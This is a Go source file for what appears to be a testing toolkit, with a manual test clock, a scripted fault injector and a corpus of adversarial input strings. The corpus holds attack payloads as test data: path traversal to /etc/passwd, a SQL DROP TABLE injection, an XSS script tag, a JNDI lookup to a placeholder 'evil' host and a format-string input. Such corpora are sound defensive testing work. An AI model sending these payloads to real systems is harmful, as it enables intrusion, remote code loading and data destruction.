// Package evalkit: implementation. Deterministic clocks, scripted
// fault injection, adversarial corpus; see doc.go.
package evalkit

import (
	"strings"
	"sync"
	"time"
)

// Clock abstracts time (production uses SystemClock; tests use
// ManualClock for determinism).
type Clock interface {
	Now() time.Time
}

// SystemClock is the real clock.
type SystemClock struct{}

// Now returns time.Now in UTC.
func (SystemClock) Now() time.Time { return time.Now().UTC() }

// ManualClock is a test clock advanced explicitly. Zero value is
// usable (starts at Unix epoch UTC). Thread-safe.
type ManualClock struct {
	mu  sync.Mutex
	now time.Time
	set bool
}

// NewManualClock starts at t.
func NewManualClock(t time.Time) *ManualClock {
	return &ManualClock{now: t.UTC(), set: true}
}

// Now returns the current manual time.
func (c *ManualClock) Now() time.Time {
	c.mu.Lock()
	defer c.mu.Unlock()
	if !c.set {
		c.now = time.Unix(0, 0).UTC()
		c.set = true
	}
	return c.now
}

// Advance moves the clock forward (negative durations panic:
// time never flows backward, even in tests).
func (c *ManualClock) Advance(d time.Duration) {
	if d < 0 {
		panic("evalkit: negative Advance")
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	if !c.set {
		c.now = time.Unix(0, 0).UTC()
		c.set = true
	}
	c.now = c.now.Add(d)
}

// Failer replays a scripted error sequence (nil = success). Past
// the script end it fails OPEN (nil) so tests observe exactly the
// scripted faults. Thread-safe; Calls counts consumptions.
type Failer struct {
	mu     sync.Mutex
	script []error
	calls  int
}

// NewFailer builds a Failer over script (copied).
func NewFailer(script ...error) *Failer {
	return &Failer{script: append([]error(nil), script...)}
}

// Next returns the next scripted error (nil past the end).
func (f *Failer) Next() error {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.calls++
	if f.calls-1 < len(f.script) {
		return f.script[f.calls-1]
	}
	return nil
}

// Calls reports consumptions so far.
func (f *Failer) Calls() int {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.calls
}

// Exhausted reports the script fully consumed.
func (f *Failer) Exhausted() bool {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.calls >= len(f.script)
}

// AdversarialStrings is a curated nasty-input corpus: empty,
// whitespace, oversize, unicode, null bytes, newlines, quotes,
// path traversal, and SQL/HTML metacharacters. Deterministic
// order; callers iterate all of it (no sampling).
func AdversarialStrings() []string {
	return []string{
		"",
		" ",
		"\t\n\r",
		"x",
		strings.Repeat("x", 20000),
		"héllo→世界",
		"a\x00b",
		"line1\nline2",
		"o'Brien",
		`"quoted"`,
		"../../etc/passwd",
		"..\\windows\\system32",
		"'; DROP TABLE t; --",
		"<script>alert(1)</script>",
		"${jndi:ldap://evil/x}",
		"%s%s%s%n",
		"a very long domain label that keeps going and going and going.example.com",
		"-1",
		"99999999999999999999999999",
		"true",
		"null",
	}
}
